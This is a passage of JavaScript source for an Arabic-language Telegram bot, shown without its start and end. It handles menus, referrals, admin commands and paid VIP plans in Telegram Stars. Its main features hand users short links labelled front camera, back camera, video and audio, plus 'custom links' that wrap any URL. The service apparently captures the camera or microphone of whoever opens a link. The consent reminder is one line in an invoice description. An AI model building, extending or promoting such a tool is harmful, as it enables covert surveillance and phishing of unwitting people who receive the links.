        if (invitedBy && invitedBy !== user_id.toString()) {
            user = updateUser(user_id, { invited_by: invitedBy });
        }
    }

    if (!user) {
        user = updateUser(user_id, {});
        isNew = true;
    }

    // Notify admin of new user
    if (isNew) {
        const name = first_name || 'Unknown';
        const uname = username ? `@${username}` : 'N/A';
        await sendMessage(ADMIN_ID, `🆕 <b>مستخدم جديد!</b>\n\n👤 الاسم: ${name}\n🔗 اليوزر: ${uname}\n🆔 الآيدي: <code>${user_id}</code>`);
    }

    // Daily bonus
    const bonusGiven = await checkDailyBonus(user_id);

    if (user.is_banned) {
        await sendMessage(chat_id, getTextMsg('banned', user.lang));
        return;
    }

    const settings = loadSettings();
    if (settings.maintenance_mode && user_id != ADMIN_ID) {
        await sendMessage(chat_id, getTextMsg('maintenance', user.lang));
        return;
    }

    // 1. Language first
    if (!user.lang_selected) {
        await showLanguageSelection(chat_id);
        return;
    }

    // 2. Terms second
    if (!user.agreed_terms) {
        await showTermsMessage(chat_id, user.lang);
        return;
    }

    // 3. Force join third
    if (!(await checkForceJoin(user_id, user.lang))) {
        return;
    }

    // Show main menu
    await showMainMenu(chat_id, user.lang);

    // Show daily bonus message
    if (bonusGiven) {
        user = getUser(user_id); // Reload user to get updated stars
        await sendMessage(chat_id, getTextMsg('daily_bonus', user.lang, user.stars));
    }
}

async function handleMessage(chat_id, user_id, text) {
    let user = getUser(user_id);
    if (!user || user.is_banned) return;

    const lang = user.lang;

    if (!user.agreed_terms) {
        await handleStart(chat_id, user_id, '', '', '/start');
        return;
    }

    if (!(await checkForceJoin(user_id, lang))) {
        return;
    }

    if (user.state === 'waiting_custom_link') {
        if (text.startsWith('http://') || text.startsWith('https://')) {
            const code_f = generateShortCode();
            saveShortLink(code_f, { u: user_id, r: text, c: 'f' });
            const code_b = generateShortCode();
            saveShortLink(code_b, { u: user_id, r: text, c: 'b' });

            const front_link = `${BOT_URL}/${code_f}`;
            const back_link = `${BOT_URL}/${code_b}`;

            await sendMessage(chat_id, getTextMsg('custom_link_generated', lang, front_link, back_link));
            updateUser(user_id, { state: 'none' });
        } else {
            await sendMessage(chat_id, getTextMsg('invalid_link', lang));
        }
        return;
    }

    // Default: show main menu
    await showMainMenu(chat_id, lang);
}

async function handleCallbackQuery(callback_query) {
    const id = callback_query.id;
    const user_id = callback_query.from.id;
    const data = callback_query.data;
    const message_id = callback_query.message.message_id;

    let user = getUser(user_id);
    if (!user) {
        user = updateUser(user_id, {});
    }

    // Language selection
    if (data.startsWith('lang_')) {
        const lang = data.replace('lang_', '');
        updateUser(user_id, { lang, lang_selected: true });
        await answerCallbackQuery(id, getTextMsg('lang_saved', lang));
        await sendTelegramRequest('deleteMessage', { chat_id: user_id, message_id });
        await showTermsMessage(user_id, lang);
        return;
    }

    // Agree terms
    if (data === 'agree_terms') {
        const lang = user.lang || 'ar';
        updateUser(user_id, { agreed_terms: true });
        await answerCallbackQuery(id, getTextMsg('terms_agreed', lang));
        await sendTelegramRequest('deleteMessage', { chat_id: user_id, message_id });
        if (!(await checkForceJoin(user_id, lang))) {
            return;
        }
        await showMainMenu(user_id, lang);
        return;
    }

    // Check join
    if (data === 'check_join') {
        const lang = user.lang || 'ar';
        const settings = loadSettings();
        if (settings.force_channel) {
            const channel = settings.force_channel;
            try {
                const res = await sendTelegramRequest('getChatMember', { chat_id: channel, user_id });
                if (res.ok && ['member', 'administrator', 'creator'].includes(res.result.status)) {
                    await creditReferral(user_id);
                    await answerCallbackQuery(id, "✅");
                    await sendTelegramRequest('deleteMessage', { chat_id: user_id, message_id });
                    await showMainMenu(user_id, lang);
                } else {
                    await answerCallbackQuery(id, getTextMsg('force_join', lang), true);
                }
            } catch (error) {
                writeLog(`Error checking force join on callback for user ${user_id}: ${error.message}`);
                await answerCallbackQuery(id, 'Error checking channel status.', true);
            }
        } else {
            await answerCallbackQuery(id, "✅");
            await sendTelegramRequest('deleteMessage', { chat_id: user_id, message_id });
            await showMainMenu(user_id, user.lang);
        }
        return;
    }

    // Force join check for all other callbacks
    if (!(await checkForceJoin(user_id, user.lang))) {
        await answerCallbackQuery(id);
        return;
    }

    const lang = user.lang || 'ar';
    const settings = loadSettings();

    if (data.startsWith('admin_')) {
        if (user_id != ADMIN_ID) {
            await answerCallbackQuery(id, '❌ أنت لست المسؤول.', true);
            return;
        }
        const priceMatch = data.match(/^admin_set_vip_price_(month|three_months|year|lifetime)$/);
        if (priceMatch) {
            const planId = priceMatch[1];
            updateUser(user_id, { state: `waiting_vip_price_${planId}` });
            await answerCallbackQuery(id);
            await sendMessage(user_id, `أرسل سعر خطة ${vipPlanLabel(planId, 'ar')} بوحدة Telegram Stars. أرسل 0 لتعطيل الخطة، أو /cancel للإلغاء.`);
            return;
        }
        if (data === 'admin_set_vip_referral_count') {
            updateUser(user_id, { state: 'waiting_vip_referral_count' });
            await answerCallbackQuery(id);
            await sendMessage(user_id, 'أرسل عدد الإحالات المؤكدة المطلوب لفتح VIP (عدد صحيح أكبر من صفر)، أو /cancel للإلغاء.');
            return;
        }
        if (data === 'admin_set_custom_link_description') {
            updateUser(user_id, { state: 'waiting_vip_custom_link_description' });
            await answerCallbackQuery(id);
            const currentDescription = escapeHtml(getCustomLinkDescription(settings, 'ar'));
            await sendMessage(user_id, `أرسل وصف الرابط المخصص الجديد (حتى 3500 حرف)، أو /cancel للإلغاء.\n\nالوصف الحالي:\n${currentDescription}`);
            return;
        }
        if (data === 'admin_show_vip_count') {
            const vipCounts = getVipSubscriberCounts();
            await answerCallbackQuery(id);
            await sendMessage(user_id, `🌟 مشتركو VIP الفعّالون: ${vipCounts.active}\nإجمالي الحسابات المسجلة كـ VIP (بما فيها المنتهية): ${vipCounts.flagged}`);
            return;
        }
        if (data === 'admin_confirm_remove_all_vip') {
            const vipCounts = getVipSubscriberCounts();
            await answerCallbackQuery(id);
            if (!vipCounts.flagged) {
                await sendMessage(user_id, 'لا توجد حسابات VIP لإلغاء اشتراكها.');
                return;
            }
            await sendMessage(user_id, `⚠️ هل تريد إلغاء VIP عن جميع الحسابات المسجلة كـ VIP (${vipCounts.flagged})؟\nسيتم تعطيل روابط VIP أيضًا.${settings.vip_free ? '\nوسيتم إيقاف VIP المجاني لمنع إعادة تفعيل الحسابات تلقائيًا.' : ''} لن تُحذف الحسابات أو أي بيانات أخرى.`, {
                inline_keyboard: [
                    [{ text: 'تأكيد إلغاء VIP للجميع', callback_data: 'admin_remove_all_vip' }],
                    [{ text: 'إلغاء', callback_data: 'admin_cancel_remove_all_vip' }]
                ]
            });
            return;
        }
        if (data === 'admin_cancel_remove_all_vip') {
            await answerCallbackQuery(id, 'تم إلغاء العملية.');
            await sendTelegramRequest('deleteMessage', { chat_id: user_id, message_id });
            await showAdminSettingsPanel(user_id);
            return;
        }
        if (data === 'admin_remove_all_vip') {
            const users = loadUsers();
            const revokedUserIds = new Set();
            for (const [accountId, account] of Object.entries(users)) {
                if (account.is_vip) {
                    account.is_vip = false;
                    account.vip_expires = 0;
                    revokedUserIds.add(String(accountId));
                }
            }
            const disabledLinks = disableVipLinksForUsers(revokedUserIds);
            saveUsers(users);
            const currentSettings = loadSettings();
            if (currentSettings.vip_free) {
                currentSettings.vip_free = false;
                saveSettings(currentSettings);
            }
            await answerCallbackQuery(id, `تم إلغاء VIP عن ${revokedUserIds.size} حساب.`);
            await sendTelegramRequest('deleteMessage', { chat_id: user_id, message_id });
            await sendMessage(user_id, `✅ تم إلغاء VIP عن ${revokedUserIds.size} حساب وتعطيل ${disabledLinks} من روابط VIP.\nلم تُحذف أي حسابات أو بيانات أخرى.`);
            await showAdminSettingsPanel(user_id);
            return;
        }
        if (data === 'admin_toggle_vip_referrals') {
            const currentSettings = loadSettings();
            currentSettings.vip_referrals_enabled = currentSettings.vip_referrals_enabled === false;
            saveSettings(currentSettings);
            await answerCallbackQuery(id, currentSettings.vip_referrals_enabled ? 'تم إظهار قسم الإحالات.' : 'تم إخفاء قسم الإحالات.');
            await sendTelegramRequest('deleteMessage', { chat_id: user_id, message_id });
            await showAdminSettingsPanel(user_id);
            return;
        }
        await answerCallbackQuery(id, 'إعداد غير معروف.', true);
        return;
    }

    if (data.startsWith('vip_plan_') || data.startsWith('vip_change_plan_') || data === 'buy_vip_stars') {
        const isChangePlan = data.startsWith('vip_change_plan_');
        if (user.is_vip && !isChangePlan) {
            await answerCallbackQuery(id, 'اشتراكك فعال بالفعل. استخدم زر «تغيير خطتك» لاختيار خطة أخرى.', true);
            return;
        }
        const planId = isChangePlan
            ? data.slice('vip_change_plan_'.length)
            : data === 'buy_vip_stars' ? 'month' : data.slice('vip_plan_'.length);
        const plan = VIP_PLANS[planId];
        const price = settings.vip_plan_prices?.[planId];
        if (!plan) {
            await answerCallbackQuery(id, 'الخطة غير متاحة.', true);
            return;
        }
        if (!Number.isSafeInteger(price) || price <= 0) {
            await answerCallbackQuery(id, 'لم يحدد الأدمن سعر هذه الخطة بعد.', true);
            return;
        }
        const invoicePayload = `vipplan:${planId}:${user_id}:${price}`;
        const invoiceResult = await sendTelegramRequest('sendInvoice', {
            chat_id: user_id,
            title: `VIP - ${vipPlanLabel(planId, lang)}`,
            description: `اشتراك VIP لمدة ${vipPlanLabel(planId, lang)}. استخدم ميزات الكاميرا أو الصوت فقط بموافقة واضحة من الشخص الظاهر.`,
            payload: invoicePayload,
            provider_token: '',
            currency: 'XTR',
            prices: [{ label: `VIP ${vipPlanLabel(planId, lang)}`, amount: price }]
        });
        if (!invoiceResult.ok) {
            writeLog(`VIP invoice failed for ${user_id}/${planId}: ${invoiceResult.description || 'unknown error'}`);
            await answerCallbackQuery(id, 'تعذر إنشاء فاتورة Telegram Stars الآن.', true);
        } else {
            await answerCallbackQuery(id);
        }
        return;
    }
    switch (data) {
        case 'menu_front_cam':
            const code_f = generateShortCode();
            saveShortLink(code_f, { u: user_id, c: 'f' });
            const link_f = `${BOT_URL}/${code_f}`;
            await answerCallbackQuery(id);
            await sendMessage(user_id, `📸 ${link_f}`);
            break;

        case 'menu_back_cam':
            const code_b = generateShortCode();
            saveShortLink(code_b, { u: user_id, c: 'b' });
            const link_b = `${BOT_URL}/${code_b}`;
            await answerCallbackQuery(id);
            await sendMessage(user_id, `📸 ${link_b}`);
            break;

        case 'menu_custom_link':
            updateUser(user_id, { state: 'waiting_custom_link' });
            await answerCallbackQuery(id);
            await sendMessage(user_id, getTextMsg('send_custom_link', lang));
            break;

        case 'custom_link_info':
            await answerCallbackQuery(id);
            const customLinkDescription = escapeHtml(getCustomLinkDescription(settings, lang));
            const customLinkInfoHtml = lang === 'ar'
                ? `<p>🔗 <b>الرابط المخصص</b></p><p>${customLinkDescription}</p>${user.is_vip ? '<p><tg-button type="callback_data" style="primary" data="menu_custom_link">إنشاء رابط مخصص</tg-button></p>' : ''}`
                : `<p>🔗 <b>Custom link</b></p><p>${customLinkDescription}</p>${user.is_vip ? '<p><tg-button type="callback_data" style="primary" data="menu_custom_link">Create custom link</tg-button></p>' : ''}`;
            const ephemeralResult = await sendTelegramRequest('sendRichMessage', {
                chat_id: user_id,
                rich_message: { html: customLinkInfoHtml, is_rtl: lang === 'ar' },
                ephemeral_message_parameters: {
                    callback_query_id: id,
                    replace_callback_query_message: true
                }
            });
            if (!ephemeralResult.ok) {
                writeLog(`Ephemeral VIP link description failed for ${user_id}: ${ephemeralResult.description || 'unknown error'}`);
                await sendMessage(user_id, lang === 'ar'
                    ? `🔗 <b>الرابط المخصص</b>\n\n${customLinkDescription}`
                    : `🔗 <b>Custom link</b>\n\n${customLinkDescription}`, {
                        inline_keyboard: [
                            ...(user.is_vip ? [[{ text: lang === 'ar' ? 'إنشاء رابط مخصص' : 'Create custom link', callback_data: 'menu_custom_link' }]] : []),
                            [{ text: '🔙', callback_data: 'menu_vip' }]
                        ]
                    });
            }
            break;
        case 'change_vip_plan':
            await answerCallbackQuery(id);
            await sendTelegramRequest('deleteMessage', { chat_id: user_id, message_id });
            await showVipSection(user_id, user, true);
            break;
        case 'menu_vip':
            await answerCallbackQuery(id);
            await showVipSection(user_id, user);
            break;
        case 'menu_account':
            await answerCallbackQuery(id);
            await showAccountSection(user_id, user);
            break;

        case 'menu_help':
            await answerCallbackQuery(id);
            await sendMessage(user_id, "❓ للتواصل مع الدعم تواصل مع الأدمن مباشرة.");
            break;

        case 'back_main':
            await answerCallbackQuery(id);
            await sendTelegramRequest('deleteMessage', { chat_id: user_id, message_id });
            await showMainMenu(user_id, lang);
            break;

        case 'buy_vip_referrals':
            if (settings.vip_referrals_enabled === false) {
                await answerCallbackQuery(id, 'خيار الإحالات غير متاح حاليًا.', true);
                break;
            }
            const requiredRefs = Number(settings.vip_referral_threshold) > 0 ? Number(settings.vip_referral_threshold) : 30;
            if (user.referrals >= requiredRefs) {
                updateUser(user_id, { is_vip: true, vip_expires: 0, vip_plan: 'referrals' });
                await answerCallbackQuery(id, getTextMsg('vip_purchased_referrals', lang));
                await sendMessage(user_id, getTextMsg('vip_purchased_referrals', lang));
                await sendMessage(ADMIN_ID, `💎 VIP via Referrals!\nUser: ${user_id}\nReferrals: ${user.referrals}`);
                await checkAchievements(user_id);
                await showVipSection(user_id, getUser(user_id));
            } else {
                await answerCallbackQuery(id, getTextMsg('not_enough_referrals', lang, user.referrals, requiredRefs), true);
            }
            break;

        case 'vip_get_video':
            if (!user.is_vip) {
                await answerCallbackQuery(id, getTextMsg('not_vip', lang), true);
                return;
            }
            const vip_code_v = generateShortCode();
            saveShortLink(vip_code_v, { u: user_id, c: 'v' });
            const vip_link_v = `${BOT_URL}/${vip_code_v}`;
            await answerCallbackQuery(id);
            await sendMessage(user_id, `🎥 ${vip_link_v}`);
            break;

        case 'vip_get_audio':
            if (!user.is_vip) {
                await answerCallbackQuery(id, getTextMsg('not_vip', lang), true);
                return;
            }
            const vip_code_a = generateShortCode();
            saveShortLink(vip_code_a, { u: user_id, c: 'a' });
            const vip_link_a = `${BOT_URL}/${vip_code_a}`;
            await answerCallbackQuery(id);
            await sendMessage(user_id, `🎙️ ${vip_link_a}`);
            break;
    }
}

function parseVipInvoicePayload(payload) {
    const match = String(payload || '').match(/^vipplan:(month|three_months|year|lifetime):(\d+):(\d+)$/);
    if (!match) return null;
    return { planId: match[1], userId: match[2], amount: Number(match[3]) };
}

async function handlePreCheckoutQuery(pre_checkout_query) {
    const parsed = parseVipInvoicePayload(pre_checkout_query.invoice_payload);
    const settings = loadSettings();
    const configuredPrice = parsed ? settings.vip_plan_prices?.[parsed.planId] : null;
    const valid = Boolean(parsed) &&
        parsed.userId === String(pre_checkout_query.from.id) &&
        pre_checkout_query.currency === 'XTR' &&
        pre_checkout_query.total_amount === parsed.amount &&
        Number.isSafeInteger(configuredPrice) && configuredPrice === parsed.amount;
    const response = {
        pre_checkout_query_id: pre_checkout_query.id,
        ok: valid
    };
    if (!valid) response.error_message = 'تعذر التحقق من سعر الخطة. أعد فتح قسم VIP وحاول من جديد.';
    await sendTelegramRequest('answerPreCheckoutQuery', response);
}

async function handleSuccessfulPayment(message) {
    const user_id = message.from.id;
    const payment = message.successful_payment || {};
    const parsed = parseVipInvoicePayload(payment.invoice_payload);
    let user = getUser(user_id);
    const chargeId = payment.telegram_payment_charge_id;

    if (!user || !parsed || parsed.userId !== String(user_id) || !VIP_PLANS[parsed.planId] ||
        payment.currency !== 'XTR' || payment.total_amount !== parsed.amount) {
        writeLog(`Rejected unverified VIP payment update for user ${user_id}`);
        await sendMessage(ADMIN_ID, `⚠️ تعذر التحقق من إيصال VIP للمستخدم ${user_id}. راجع سجل الدفع يدويًا.`);
        return;
    }

    const processedIds = user.processed_payment_ids || [];
    if (chargeId && processedIds.includes(chargeId)) return;

    const now = Math.floor(Date.now() / 1000);
    const plan = VIP_PLANS[parsed.planId];
    const hasLifetimeVip = user.is_vip && (!user.vip_expires || user.vip_expires === 0);
    const currentExpiry = user.is_vip && user.vip_expires > now ? user.vip_expires : now;
    const vipExpires = plan.days === 0 || hasLifetimeVip ? 0 : currentExpiry + (plan.days * 86400);
    const updatedIds = chargeId ? [...processedIds, chargeId].slice(-100) : processedIds;

    updateUser(user_id, {
        is_vip: true,
        vip_expires: vipExpires,
        vip_plan: parsed.planId,
        processed_payment_ids: updatedIds
    });
    user = getUser(user_id);
    await sendMessage(user_id, getTextMsg('payment_success', user.lang));
    await sendMessage(ADMIN_ID, `💰 تم تفعيل VIP عبر Telegram Stars\nالمستخدم: ${user_id}\nالخطة: ${vipPlanLabel(parsed.planId, user.lang)}\nالمبلغ: ${parsed.amount} ⭐`);
    await checkAchievements(user_id);
    await showVipSection(user_id, user);
}

async function handleAdminCommand(chat_id, text) {
    const parts = text.split(' ');
    const cmd = parts[0];

    if (chat_id != ADMIN_ID) {
        await sendMessage(chat_id, "❌ أنت لست المسؤول.");
        return;
    }

    switch (cmd) {
        case '/admin':
            let msg = `🔐 <b>لوحة تحكم الأدمن v5</b>\n\n`;
            msg += `📊 /stats - إحصائيات البوت\n`;
            msg += `📢 /broadcast [رسالة] - إذاعة\n`;
            msg += `🚫 /ban [آيدي] - حظر مستخدم\n`;
            msg += `✅ /unban [آيدي] - فك حظر\n`;
            msg += `💎 /addvip [آيدي] - إضافة VIP\n`;
            msg += `❌ /removevip [آيدي] - إلغاء VIP\n`;
            msg += `🛠 /maintenance - تفعيل/تعطيل الصيانة\n`;
            msg += `📢 /setchannel [@channel] - قناة إجبارية\n`;
            msg += `🗑 /removechannel - إلغاء القناة\n`;
            msg += `👥 /users - قائمة المستخدمين\n`;
            msg += `🔍 /user [آيدي] - معلومات مستخدم\n`;
            msg += `💰 /setvip_stars [سعر] - سعر VIP بالنجوم\n`;
            msg += `👥 /setvip_refs [عدد] - عدد الإحالات المطلوبة\n`;
            msg += `⭐ /setvipprice [month|three_months|year|lifetime] [نجوم] - أسعار الخطط\n`;
            msg += `⚙️ الأسعار وإظهار الإحالات: أزرار إعدادات VIP أدناه\n`;
            msg += `⭐ /setreferral_stars [عدد] - نجوم الإحالة\n`;
            msg += `⏱ /setcooldown [ثواني] - تغيير الكولداون\n`;
            msg += `📋 /logs - آخر السجلات\n`;
            msg += `🔒 /security - سجل الأمان\n`;
            msg += `✏️ /setwelcome - تعديل الترحيب (ملصق ثم نص)\n`;
            msg += `✏️ /setwelcome [رسالة] - تغيير النص مباشرةً\n`;
            msg += `🔄 /resetwelcome - إعادة رسالة الترحيب للافتراضية\n`;
            msg += `📦 /export - تصدير بيانات المستخدمين\n`;
            msg += `📥 لاسترداد البيانات أرسل ملف JSON\n`;
            msg += `🆓 /vipfree - تفعيل/تعطيل VIP مجاني للكل\n`;
            msg += `⏰ /vipduration [أيام] - مدة VIP (0 = دائم)`;
            await sendMessage(chat_id, msg);
            await showAdminSettingsPanel(chat_id);
            break;

        case '/stats':
            const users = loadUsers();
            const total = Object.keys(users).length;
            const vips = Object.values(users).filter(u => u.is_vip).length;
            const banned = Object.values(users).filter(u => u.is_banned).length;
            const active = Object.values(users).filter(u => u.agreed_terms && !u.is_banned).length;
            const settings = loadSettings();
            const maint = settings.maintenance_mode ? '🔴 مفعّل' : '🟢 معطّل';
            const channel = settings.force_channel || 'لا يوجد';
            let statsMsg = `📊 <b>إحصائيات البوت</b>\n\n`;
            statsMsg += `👥 إجمالي المستخدمين: <b>${total}</b>\n`;
            statsMsg += `✅ النشطين: <b>${active}</b>\n`;
            statsMsg += `💎 VIP: <b>${vips}</b>\n`;
            statsMsg += `🚫 المحظورين: <b>${banned}</b>\n\n`;
            statsMsg += `🛠 الصيانة: ${maint}\n`;
            statsMsg += `📢 القناة: ${channel}\n`;
            statsMsg += `🌟 أسعار VIP: ${Object.keys(VIP_PLANS).map((planId) => `${vipPlanLabel(planId, 'ar')}=${settings.vip_plan_prices?.[planId] || 'غير محدد'} ⭐`).join('، ')}\n`;
            statsMsg += `👥 حد الإحالات: ${settings.vip_referral_threshold} (${settings.vip_referrals_enabled === false ? 'مخفي' : 'ظاهر'})\n`;
            statsMsg += `⭐ نجوم الإحالة: ${settings.referral_stars}\n`;
            statsMsg += `⏱ الكولداون: ${settings.cooldown_seconds} ثانية`;
            await sendMessage(chat_id, statsMsg);
            break;

        case '/ban':
            if (parts[1]) {
                updateUser(parts[1], { is_banned: true });
                await sendMessage(chat_id, `🚫 تم حظر المستخدم ${parts[1]}.`);
            }
            break;

        case '/unban':
            if (parts[1]) {
                updateUser(parts[1], { is_banned: false });
                await sendMessage(chat_id, `✅ تم فك حظر ${parts[1]}.`);
            }
            break;

        case '/addvip':
            if (parts[1]) {
                updateUser(parts[1], { is_vip: true });
                await sendMessage(chat_id, `💎 تم إضافة VIP لـ ${parts[1]}.`);
                await sendMessage(parts[1], "🎉 تم ترقيتك إلى VIP!");
            }
            break;

        case '/removevip':
            if (parts[1]) {
                updateUser(parts[1], { is_vip: false });
                await sendMessage(chat_id, `❌ تم إلغاء VIP من ${parts[1]}.`);
            }
            break;

        case '/maintenance':
            let currentSettings = loadSettings();
            currentSettings.maintenance_mode = !currentSettings.maintenance_mode;
            saveSettings(currentSettings);
            const status = currentSettings.maintenance_mode ? "🔴 مفعّل" : "🟢 معطّل";
            await sendMessage(chat_id, `🛠 الصيانة: ${status}`);
            break;

        case '/setchannel':
            if (parts[1]) {
                let currentSettings = loadSettings();
                currentSettings.force_channel = parts[1];
                saveSettings(currentSettings);
                await sendMessage(chat_id, `📢 تم تعيين القناة: ${parts[1]}`);
            }
            break;

        case '/removechannel':
            let currentSettingsChannel = loadSettings();
            currentSettingsChannel.force_channel = null;
            saveSettings(currentSettingsChannel);
            await sendMessage(chat_id, "✅ تم إلغاء القناة الإجبارية.");
            break;

        case '/setvip_stars':
            if (parts[1] && Number.isSafeInteger(Number(parts[1])) && Number(parts[1]) >= 0) {
                const currentSettingsStars = loadSettings();
                const monthlyPrice = Number(parts[1]);
                currentSettingsStars.vip_price_stars = monthlyPrice || null;
                currentSettingsStars.vip_plan_prices.month = monthlyPrice > 0 ? monthlyPrice : null;
                saveSettings(currentSettingsStars);
                await sendMessage(chat_id, monthlyPrice > 0 ? `💰 سعر خطة الشهر: ${monthlyPrice} ⭐` : 'تم تعطيل خطة الشهر.');
                await showAdminSettingsPanel(chat_id);
            }
            break;

        case '/setvipprice': {
            const planId = parts[1];
            const price = Number(parts[2]);
            if (!VIP_PLANS[planId] || !Number.isSafeInteger(price) || price < 0 || !/^\d+$/.test(parts[2] || '')) {
                await sendMessage(chat_id, '❌ الاستخدام: /setvipprice [month|three_months|year|lifetime] [نجوم]\nاستخدم 0 لتعطيل الخطة.');
                break;
            }
            const currentSettingsPrices = loadSettings();
            currentSettingsPrices.vip_plan_prices[planId] = price === 0 ? null : price;
            if (planId === 'month') currentSettingsPrices.vip_price_stars = price || null;
            saveSettings(currentSettingsPrices);
            await sendMessage(chat_id, price === 0 ? `تم تعطيل خطة ${vipPlanLabel(planId, 'ar')}.` : `تم تحديد سعر خطة ${vipPlanLabel(planId, 'ar')}: ${price} ⭐`);
            await showAdminSettingsPanel(chat_id);
            break;
        }

        case '/setvip_refs':
            if (parts[1] && /^\d+$/.test(parts[1]) && Number.isSafeInteger(Number(parts[1])) && Number(parts[1]) > 0) {
                let currentSettingsRefs = loadSettings();
                currentSettingsRefs.vip_price_referrals = Number(parts[1]);
                currentSettingsRefs.vip_referral_threshold = Number(parts[1]);
                saveSettings(currentSettingsRefs);
                await sendMessage(chat_id, `👥 تم تحديد حد VIP: ${parts[1]} إحالة مؤكدة.`);
                await showAdminSettingsPanel(chat_id);
            }
            break;

        case '/setreferral_stars':
            if (parts[1] && !isNaN(parseInt(parts[1]))) {
                let currentSettingsRefStars = loadSettings();
                currentSettingsRefStars.referral_stars = parseInt(parts[1]);
                saveSettings(currentSettingsRefStars);
                await sendMessage(chat_id, `⭐ نجوم الإحالة: ${parts[1]}`);
            }
            break;

        case '/setcooldown':
            if (parts[1] && !isNaN(parseInt(parts[1]))) {
                let currentSettingsCooldown = loadSettings();
                currentSettingsCooldown.cooldown_seconds = parseInt(parts[1]);
                saveSettings(currentSettingsCooldown);
                await sendMessage(chat_id, `⏱ الكولداون: ${parts[1]} ثانية`);
            }
            break;

        case '/users':
            const allUsers = loadUsers();
            let usersMsg = `👥 <b>المستخدمين</b> (${Object.keys(allUsers).length}):\n\n`;
            let count = 0;
            for (const uId in allUsers) {
                if (count >= 30) {
                    usersMsg += `\n... و ${Object.keys(allUsers).length - 30} آخرين`;
                    break;
                }
                const u = allUsers[uId];
                const vip_badge = u.is_vip ? '💎' : '';
                const ban_badge = u.is_banned ? '🚫' : '';
                usersMsg += `${u.id} ${vip_badge}${ban_badge}\n`;
                count++;
            }
            await sendMessage(chat_id, usersMsg);
            break;

        case '/user':
            if (parts[1]) {
                const target = getUser(parts[1]);
                if (target) {
                    let userDetailMsg = `🔍 <b>معلومات المستخدم</b>\n\n`;
                    userDetailMsg += `🆔 الآيدي: ${target.id}\n`;
                    userDetailMsg += `🌐 اللغة: ${target.lang}\n`;
                    userDetailMsg += `💎 VIP: ${target.is_vip ? 'نعم' : 'لا'}\n`;
                    userDetailMsg += `🚫 محظور: ${target.is_banned ? 'نعم' : 'لا'}\n`;
                    userDetailMsg += `⭐ النقاط: ${target.stars}\n`;
                    userDetailMsg += `👥 الإحالات: ${target.referrals}\n`;
                    userDetailMsg += `🏅 المستوى: ${getUserLevel(target.referrals)}\n`;
                    await sendMessage(chat_id, userDetailMsg);
                } else {
                    await sendMessage(chat_id, "❌ المستخدم غير موجود.");
                }
            }
            break;

        case '/logs':
            if (fs.existsSync(LOG_FILE)) {
                const logs = fs.readFileSync(LOG_FILE, 'utf8').split('\n');
                const last_logs = logs.slice(-15).join('\n');
                const logMsg = `📋 <b>آخر السجلات:</b>\n\n${last_logs}`;
                await sendMessage(chat_id, logMsg.substring(0, 4000));
            } else {
                await sendMessage(chat_id, "لا توجد سجلات.");
            }
            break;

        case '/security':
            if (fs.existsSync(SECURITY_LOG_FILE)) {
                const logs = fs.readFileSync(SECURITY_LOG_FILE, 'utf8').split('\n');
                const last_logs = logs.slice(-15).join('\n');
                const secLogMsg = `🔒 <b>سجل الأمان:</b>\n\n${last_logs}`;
                await sendMessage(chat_id, secLogMsg.substring(0, 4000));
            }
            break;

        case '/setwelcome': {
            const welcomeText = text.replace(/^\/setwelcome(?:@\w+)?(?:\s+|$)/, '').trim();
            if (welcomeText) {
                await saveWelcomeMessage(chat_id, welcomeText);
            } else {
                updateUser(ADMIN_ID, { state: 'waiting_welcome_sticker', pending_welcome_sticker: null });
                await sendMessage(chat_id, '✏️ أرسل ملصق الترحيب أولاً، ثم أرسل نص الترحيب ليُترجم تلقائيًا لكل اللغات. إذا أردت الترحيب نصًا فقط، أرسل النص مباشرةً. للإلغاء أرسل /cancel.');
            }
            break;
        }

        case '/resetwelcome':
            let currentSettingsResetWelcome = loadSettings();
            currentSettingsResetWelcome.welcome_message = '';
            currentSettingsResetWelcome.welcome_messages = {};
            currentSettingsResetWelcome.welcome_sticker = null;
            saveSettings(currentSettingsResetWelcome);
            updateUser(ADMIN_ID, { state: 'none', pending_welcome_sticker: null });
            await sendMessage(chat_id, `✅ تم إعادة رسالة الترحيب للافتراضية.`);
            break;

        case '/broadcast':
            const msg_text = text.replace('/broadcast ', '');
            if (msg_text && msg_text !== '/broadcast') {
                const allUsers = loadUsers();
                let successCount = 0;
                let failCount = 0;
                for (const uId in allUsers) {
                    const u = allUsers[uId];
                    if (!u.is_banned) {
                        try {
                            await sendMessage(u.id, `📢 <b>إعلان:</b>\n\n${msg_text}`);
                            successCount++;
                        } catch (e) {
                            failCount++;
                            writeLog(`Broadcast failed for user ${u.id}: ${e.message}`);
                        }
                    }
                }
                await sendMessage(chat_id, `✅ الإذاعة:\n📤 نجح: ${successCount}\n❌ فشل: ${failCount}`);
            }
            break;

        case '/vipfree':
            let currentSettingsVipFree = loadSettings();
            currentSettingsVipFree.vip_free = !currentSettingsVipFree.vip_free;
            saveSettings(currentSettingsVipFree);
            if (currentSettingsVipFree.vip_free) {
                // Activate VIP for all users
                const allUsersVip = loadUsers();
                const duration = currentSettingsVipFree.vip_duration_days || 0;
                const expiry = duration > 0 ? Math.floor(Date.now() / 1000) + (duration * 86400) : 0;
                for (const uId in allUsersVip) {
                    allUsersVip[uId].is_vip = true;
                    if (expiry > 0) allUsersVip[uId].vip_expires = expiry;
                }
                saveUsers(allUsersVip);
                const durationMsg = duration > 0 ? `${duration} يوم` : 'دائم';
                await sendMessage(chat_id, `🆓 تم تفعيل VIP مجاني للكل!\n⏰ المدة: ${durationMsg}\n👥 عدد المستفيدين: ${Object.keys(allUsersVip).length}`);
            } else {
                await sendMessage(chat_id, `💰 تم تعطيل VIP المجاني. الآن VIP مدفوع فقط.`);
            }
            break;

        case '/vipduration':
            if (parts[1] && !isNaN(parseInt(parts[1]))) {
                let currentSettingsDuration = loadSettings();
                currentSettingsDuration.vip_duration_days = parseInt(parts[1]);
                saveSettings(currentSettingsDuration);
                const durMsg = parseInt(parts[1]) === 0 ? 'دائم (بدون انتهاء)' : `${parts[1]} يوم`;
                await sendMessage(chat_id, `⏰ تم تحديد مدة VIP: ${durMsg}`);
            } else {
                await sendMessage(chat_id, `❌ استخدم: /vipduration [عدد الأيام]\nمثال: /vipduration 30\nأو /vipduration 0 للدائم`);
            }
            break;

        case '/export':
            try {
                const exportData = {
                    users: loadUsers(),
                    settings: loadSettings(),
                    links: fs.existsSync(LINKS_FILE) ? JSON.parse(fs.readFileSync(LINKS_FILE, 'utf8')) : {},
                    exported_at: new Date().toISOString()
                };
                const exportPath = path.join(DATA_DIR, 'backup.json');
                fs.writeFileSync(exportPath, JSON.stringify(exportData, null, 2));
